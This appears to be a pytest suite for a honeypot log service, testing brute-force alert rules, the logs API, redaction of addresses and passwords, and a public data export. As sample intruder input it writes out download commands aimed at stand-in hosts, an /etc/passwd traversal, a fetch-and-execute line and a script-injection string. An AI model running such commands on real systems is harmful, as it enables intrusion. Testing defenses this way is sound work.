import hashlib
import json
import sqlite3
from datetime import datetime, timedelta, timezone

import pytest
from fastapi.testclient import TestClient

from app import export_public
from app.api.routes import logs as logs_route
from app.main import app
from app.services import redact
from app.services.cowrie_store import CowrieStore

NOW = datetime(2026, 12, 26, 12, tzinfo=timezone.utc)
OLD = NOW - timedelta(days=3)
HEADERS = {"X-Agent-Token": "test-agent-token"}


def event(kind, at=0, session="s1", ip="203.0.113.9", start=OLD, **fields):
    ts = (start + timedelta(seconds=at)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
    base = {"source": "cowrie", "eventtype": kind, "session": session, "srcip": ip, "timestamp": ts, **fields}
    return {**base, "eventid": hashlib.sha256(json.dumps(base).encode()).hexdigest()}


def fail(at, username="root", password="123456", **fields):
    return event("login_failed", at, username=username, password=password, auth="password", **fields)


def success(at, **fields):
    return event("login_success", at, username="root", password="password", auth="password", **fields)


@pytest.fixture
def store(tmp_path):
    return CowrieStore(str(tmp_path / "c.sqlite3"))


def rules(store):
    return [(a["rule"], a["count"]) for a in store.alerts()]


# --- rules


def test_brute_force_needs_five_failures(store):
    store.add([fail(i) for i in range(4)])
    assert rules(store) == []
    store.add([fail(4)])
    assert rules(store) == [("ssh_bruteforce", 5)]
    assert store.alerts()[0]["technique"] == "T1110.001"


def test_one_long_attack_is_one_alert_that_keeps_counting(store):
    store.add([fail(i) for i in range(60)])
    assert rules(store) == [("ssh_bruteforce", 60)]


def test_window_uses_event_time_and_survives_a_restart(store):
    store.add([fail(i * 200) for i in range(5)])  # 5 failures, but over 13 minutes
    assert rules(store) == []
    store.add([fail(i, ip="198.51.100.7") for i in range(4)])
    restarted = CowrieStore(store.path)
    restarted.add([fail(4, ip="198.51.100.7")])
    assert rules(restarted) == [("ssh_bruteforce", 5)]


def test_different_sources_are_not_added_together(store):
    store.add([fail(i, ip=f"203.0.113.{i}") for i in range(5)])
    assert rules(store) == []


def test_key_logins_do_not_count_as_guesses(store):
    store.add([event("login_failed", i, username="root", auth="key") for i in range(9)])
    assert rules(store) == []


def test_many_usernames(store):
    store.add([fail(i, username=name) for i, name in enumerate(["a", "b", "c", "d", "d"])])
    assert ("many_usernames", 4) not in rules(store) and "many_usernames" not in dict(rules(store))
    store.add([success(9)])
    assert dict(rules(store))["many_usernames"] == 5


def test_commands_only_alert_after_a_login_in_the_same_session(store):
    store.add([event("command", 1, text="id"), success(0, session="s2")])
    assert rules(store) == []
    store.add([event("command", 2, session="s2", text="id"), event("command", 3, session="s2", text="ls")])
    assert rules(store) == [("login_then_commands", 2)]


@pytest.mark.parametrize("kind", ["download", "download_failed", "upload"])
def test_download_attempt(store, kind):
    store.add([event(kind, 1, text="http://192.0.2.1/x")])
    assert rules(store) == [("download_attempt", 1)]


def test_saving_text_to_a_file_is_not_a_download(store):
    store.add([event("file_written", 1)])
    assert rules(store) == []


# --- repeats and storage


def test_repeats_are_dropped_and_not_counted(store):
    batch = [fail(i) for i in range(4)]
    assert store.add(batch) == 4
    assert store.add(batch) == 0
    assert rules(store) == []


def test_failed_batch_leaves_nothing_behind(store, monkeypatch):
    def explode(connection, row):
        if row["text"] == "boom":
            raise sqlite3.OperationalError("disk full")

    monkeypatch.setattr(store.rules, "run", explode)
    with pytest.raises(sqlite3.OperationalError):
        store.add([event("command", 1, text="ok"), event("command", 2, text="boom")])
    monkeypatch.undo()
    assert store.add([event("command", 1, text="ok")]) == 1


# --- API


def post(client, events):
    return client.post("/api/logs", json={"agentid": "a", "hostname": "h", "events": events}, headers=HEADERS)


def test_decoy_data_is_stored_but_never_public():
    with TestClient(app) as client:
        assert post(client, [success(0)] + [fail(i) for i in range(1, 9)]).status_code == 200
        assert client.get("/api/alerts").json() == {"alerts": []}
        paths = {route.path for route in app.routes}
    assert rules(logs_route.cowrie_store) == [("ssh_bruteforce", 8)]
    assert not [path for path in paths if "cowrie" in path or "session" in path]


def test_mixed_batch_still_runs_the_existing_rules():
    web = {"source": "nginx", "httpmethod": "GET", "httppath": "/../../etc/passwd", "srcip": "192.0.2.10"}
    with TestClient(app) as client:
        assert post(client, [web, fail(0)]).json() == {"status": "accepted", "eventcount": 2}
        assert "path_traversal" in [alert["rule"] for alert in client.get("/api/alerts").json()["alerts"]]


@pytest.mark.parametrize(
    "change",
    [{"eventid": "x"}, {"session": "../a"}, {"srcip": "nope"}, {"timestamp": "2026-13-01T00:00:00Z"}, {"eventtype": "?"}, {"text": 5}],
)
def test_badly_shaped_decoy_events_are_rejected(change):
    with TestClient(app) as client:
        assert post(client, [{**fail(0), **change}]).status_code == 422


# --- redaction


@pytest.mark.parametrize(
    "value,expected",
    [("203.0.113.9", "203.0.113.x"), ("2001:db8:1:2::9", "2001:0db8:0001::x"), ("::ffff:203.0.113.9", "203.0.113.x")],
)
def test_ip_is_shortened(value, expected):
    assert redact.ip(value) == expected


@pytest.mark.parametrize(
    "text",
    [
        "uname -a",
        "cat /proc/cpuinfo | grep model",
        "cat /etc/passwd",
        "ls -la /home",
        "chown root:root /tmp/a",
        "chmod +x setup.sh; ./setup.sh",
        "echo '<script>alert(1)</script>' > /var/www/html/index.html",
    ],
)
def test_ordinary_commands_are_unchanged(text):
    assert redact.command(text) == text


@pytest.mark.parametrize(
    "text,expected",
    [
        ("wget http://198.51.100.7/a.sh", "wget hxxp://198[.]51[.]100[.]x/a.sh"),
        ("curl https://bad.example:8080/a?id=7", "curl hxxps://bad[.]example:8080/a?[hidden]"),
        ("wget bad.example/a.sh", "wget bad[.]example/a.sh"),
        ("ping 198.51.100.7", "ping 198.51.100.x"),
        ("tftp -g -r a.sh 198.51.100.7", "tftp -g -r a.sh 198.51.100.x"),
        ("wget http://3325256711/a", "wget hxxp://[address hidden]/a"),
        ("ping 3325256711", "ping [number hidden]"),
        ("ping 2001:db8::7", "ping [address hidden]"),
        ("ssh ann@bad.example", "ssh [address hidden]"),
    ],
)
def test_addresses_and_links_are_broken(text, expected):
    assert redact.command(text) == expected


@pytest.mark.parametrize(
    "text",
    [
        'echo "root:Real-Person-77" | chpasswd',
        "echo -e 'Real-Person-77\\nReal-Person-77' | passwd",
        "mysql -u root -pReal-Person-77",
        "sshpass -p Real-Person-77 ssh x",
        "curl -u ann:Real-Person-77 http://192.0.2.1/",
        "curl http://ann:Real-Person-77@192.0.2.1/",
        "export API_KEY=Real-Person-77",
        "echo ann:Real-Person-77 >> /tmp/up",
        "useradd -p Real-Person-77 ann",
        "echo ssh-rsa AAAAB3NzaReal-Person-77 ann@Real-Person-77 >> k",
        "echo UmVhbC1QZXJzb24tNzcgUmVhbC1QZXJzb24tNzc= Real" + " x" * 1500,
        "echo '\\x52\\x65\\x61\\x6c' # Real-Person-77",
    ],
)
def test_passwords_and_keys_in_commands_are_hidden(text):
    assert "Real-Person" not in redact.command(text) and "UmVhbC1" not in redact.command(text)


# --- export


def export(store, **options):
    data = export_public.build(store, now=NOW, **options)
    return data, export_public.to_json(data)


def test_export_hides_what_it_must(store):
    store.add(
        [
            fail(0, username="ann.real@example.com", password=None),
            fail(1, username="root", password=None),
            success(2),
            event("command", 3, text="wget http://198.51.100.7/a.sh"),
            event("download_failed", 4, text="http://198.51.100.7/a.sh"),
            event("input", 5, text="Real-Person-77"),
            event("closed", 6),
        ]
    )
    data, text = export(store)
    for secret in ("203.0.113.9", "198.51.100.7", "ann.real", "Real-Person", "http://", '"s1"'):
        assert secret not in text
    session = data["sessions"][0]
    assert session["source"] == "203.0.113.x" and session["duration_s"] == 6
    assert [step.get("password") for step in session["steps"][:3]] == [None, None, "password"]
    assert session["alerts"] == ["login_then_commands", "download_attempt"]
    assert data["usernames"] == [{"name": "root", "attempts": 2}] and data["usernames_hidden"] == 1


def test_password_list_is_checked_again_at_export(store):
    store.add([fail(0, password="Real-Person-77")])
    assert "Real-Person" not in export(store)[1]


def test_export_waits_a_full_day_after_the_session_ends(store):
    start = NOW - timedelta(hours=24, minutes=1)
    store.add([success(0, start=start), event("command", 120, start=start, text="id")])
    assert export(store)[0]["totals"]["sessions"] == 0
    assert export(store, mode="local-test")[0]["totals"]["sessions"] == 1


def test_script_injection_stays_inert_text(store):
    attack = "<script>alert(1)</script>"
    store.add([fail(0, username=attack), success(1), event("command", 2, text=f"echo {attack}")])
    data, _ = export(store)
    steps = data["sessions"][0]["steps"]
    assert steps[0]["username"] is None
    assert steps[2]["text"] == f"echo {attack}"  # the site shows it with textContent


def test_final_check_refuses_unsafe_output(store):
    data = export_public.build(store, now=NOW)
    for bad in ("203.0.113.9", "http://bad.example"):
        with pytest.raises(SystemExit):
            export_public.to_json({**data, "oops": bad})
    with pytest.raises(SystemExit):
        export_public.to_json({**data, "oops": "Decoy.example.net"}, "192.0.2.50, decoy.example.net")


def test_local_test_data_cannot_go_in_the_published_folder(monkeypatch, tmp_path):
    folder = tmp_path / "watch/site/data"
    folder.mkdir(parents=True)
    monkeypatch.setattr("sys.argv", ["x", "--local-test", "--out", str(folder / "watch.json")])
    with pytest.raises(SystemExit):
        export_public.main()
    assert list(folder.iterdir()) == []


def test_rule_total_matches_daily_and_username_totals(store):
    store.add([fail(i, username=name) for i, name in enumerate(["root", "admin", "zzz-odd", "git"] * 5)])
    data, _ = export(store)
    names = sum(u["attempts"] for u in data["usernames"]) + data["usernames_other"] + data["usernames_hidden"]
    assert names == sum(d["attempts"] for d in data["daily"]) == data["totals"]["attempts"] == 20
